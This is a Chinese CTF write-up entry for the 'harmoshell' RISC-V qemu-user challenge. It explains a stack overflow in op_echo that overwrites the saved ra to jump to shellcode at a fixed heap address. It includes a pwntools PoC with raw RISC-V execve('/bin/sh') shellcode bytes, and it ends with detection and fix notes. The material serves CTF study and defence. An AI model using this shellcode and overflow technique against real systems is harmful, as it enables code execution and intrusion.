---
id: ctf-pwn-riscv-qemu-user-echo-stack-overflow-ret2heap-shellcode
title: RISC-V qemu-user 栈溢出 + 固定堆地址 ret2shellcode：echo 堆写 RISC-V shellcode，覆盖 ra 跳堆地址执行
type: scenario
domain: ctf
path: ctf/pwn
technique: riscv-qemu-user-stack-overflow-ret2heap-shellcode
tags:
- ctf
- pwn
- riscv
- qemu-user
- stack-overflow
- ret2shellcode
- ra
- shellcode
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V953
  verified_at: '2026-11-18T05:24:33+08:00'
  notes: 已对照原文核对：op_echo auStack320[264]、特定分支 _nbytes=0x200、read 0x200 栈溢出；qemu-user 无 NX/固定堆地址，echo 文件0 写 shell-storm RISC-V execve shellcode 到 0x25f10，覆盖 ra 偏移 0x138 跳堆执行；原文 img/08-11 与远程 cat flag 截图一致。未验证点：未本机复跑；CTF 题无受影响版本；frontmatter 无 sources/source_url。
url: /docs/ctf/pwn/ctf-pwn-riscv-qemu-user-echo-stack-overflow-ret2heap-shellcode/
draft: false
kb_aliases:
- harmoshell
- RISC-V ret2shellcode
- qemu-user 固定堆地址
- riscv64 shellcode
- echo 栈溢出
---

## 一句话结论

RISC-V 题 harmoshell 中 `echo` 在特定文件序号分支把 `0x200` 字节读入只有 264 字节的栈缓冲区造成栈溢出；由于 qemu-user 模拟下二进制无 NX、堆地址不随机化，可先用 `echo` 把 RISC-V `execve("/bin/sh")` shellcode 写进堆并拿到固定堆地址，再溢出覆盖非叶子函数保存在栈上的 `ra`（偏移 0x138）为该堆地址，函数 `ret` 后直接在堆上执行 shellcode。

## 原理

- **RISC-V 返回地址在栈上**：调用约定中 `jal ra, offset` 把下一条指令地址（pc+4）放入 `ra`（x1）。叶子函数不保存 `ra`；非叶子函数（如 `add2`、`op_echo`）开场 `sd ra, off(sp)` 把返回地址压栈、结尾 `ld ra, off(sp)` 恢复，这正给了栈溢出覆盖 `ra` 的机会（反汇编可见 `c.sdsp ra,0x18(sp)` / `c.ldsp ra,0x38(sp)` 等）。
- **溢出点**：`op_echo` 的栈帧 `auStack320[264]`，正常路径读取长度受限；但当 echo 的目标文件序号命中特定分支（exp 中为第 0x30 个文件）时 `_nbytes = 0x200`，`read(0, auStack320, 0x200)` 写入 0x200 字节，明显超过 264 字节缓冲区，可覆盖保存的 `ra`。
- **堆上放 shellcode**：`echo` 同时会把输入内容写入对应文件的堆缓冲区。利用第一步先对文件 `0` 执行 `echo`，把 RISC-V shellcode 写到堆；qemu-user 用户态下堆基址固定，实测 shellcode 落点为 `0x25f10`，无需泄露。
- **无 NX**：题目在 qemu-user 下无 NX（堆可执行），所以 `ret` 跳到堆地址即可执行数据。pwntools 当时不能生成 RISC-V shellcode，使用 shell-storm 上现成的 RISC-V `execve("/bin/sh")` shellcode。
- **触发顺序**：先 `touch` 出 0..0x2f 共 0x30 个文件，使下一个序号走到触发 `0x200` 读取的分支；先把 shellcode `echo` 到文件 0，再对 0x30 号文件 `echo` 溢出 payload。

## 触发条件

- 目标为在 qemu-user（qemu-riscv64）下运行的 RISC-V 程序，存在 `echo` 类写文件功能与 `read` 到栈缓冲区的路径。
- 存在“部分文件序号/分支下读取长度大于缓冲区大小”的逻辑（本例 0x200 > 264）。
- 二进制无 NX（堆/栈可执行），或已通过其他方式获得可执行内存。
- qemu-user 下堆地址固定（无 ASLR），或能先泄露堆地址。
- 能先写入 shellcode 到可执行堆区域。

## 利用步骤

1. 按 [[ctf-pwn-riscv-qemu-user-ghidra-gdb-workflow]] 用 Ghidra 逆出 `op_echo` 与 `main_handler`，确认触发 0x200 读取的文件序号与栈帧到 `ra` 的偏移（本例 0x138）。
2. 连续 `touch 0` 到 `touch 0x2f`，准备文件序号。
3. `echo` 到文件 `0` 写入 shellcode（程序会把内容存到堆缓冲区），记录其固定堆地址（本例 0x25f10）。
4. 构造 `payload = shellcode + "A"*(0x138 - len(shellcode)) + p64(堆地址)`，`echo` 到 `0x30` 号文件触发 `read(0, stack, 0x200)`。
5. 函数返回时 `ra` 被覆盖为堆地址，`ret` 后执行 shellcode 拿 shell，读 flag。

## PoC

```python
from pwn import *

shellcode = (
    "\x01\x11\x06\xec\x22\xe8\x13\x04\x21\x02\xb7\x67\x69\x6e\x93\x87"
    "\xf7\x22\x23\x30\xf4\xfe\xb7\x77\x68\x10\x33\x48\x08\x01\x05\x08"
    "\x72\x08\xb3\x87\x07\x41\x93\x87\xf7\x32\x23\x32\xf4\xfe\x93\x07"
    "\x04\xfe\x01\x46\x81\x45\x3e\x85\x93\x08\xd0\x0d\x73\x00\x00\x00"
)  # shell-storm RISC-V execve("/bin/sh")

for i in range(0x30):
    touch(str(i))            # 准备 0x30 号文件触发 0x200 读取

echo("0", shellcode)         # 堆上写入 shellcode（固定堆地址 0x25f10）
payload = shellcode
payload += "A" * (0x138 - len(payload))
payload += p64(0x25f10)      # 覆盖 ra 跳堆上 shellcode
echo(str(0x30), payload)
```

## 变体与关联

- 变体：若堆地址不固定，可先用 `cat` 类功能泄露堆内容或使用相对跳转；若开启 NX，则改为 ROP/`mprotect` 后再跳 shellcode。
- 关联：同程序的第二题 harmoshell2 去掉栈溢出、改为堆溢出打 `__free_hook`，见 [[ctf-pwn-riscv-qemu-user-echo-heap-overflow-tcache-freehook-shellcode]]。
- 关联：RISC-V 调试与调用约定见 [[ctf-pwn-riscv-qemu-user-ghidra-gdb-workflow]]；其他架构 qemu-user shellcode 经验（MIPS cache 同步、Hexagon 等）不可直接套用，RISC-V 无 I/D cache 不一致问题。
- 边界：qemu-user 与真机行为有差异；堆基址固定是模拟器特性，真实带 ASLR 环境需先泄露。

## 检测与防御

- 检测（CTF/审计）：`read` 长度参数大于目标栈缓冲区；写文件/缓冲区指针由用户输入长度累加；qemu-user 下未开 NX、地址固定即可疑。
- 修复：读取长度与缓冲区大小绑定；开启 NX/ASLR；对用户提供的长度做上限校验。
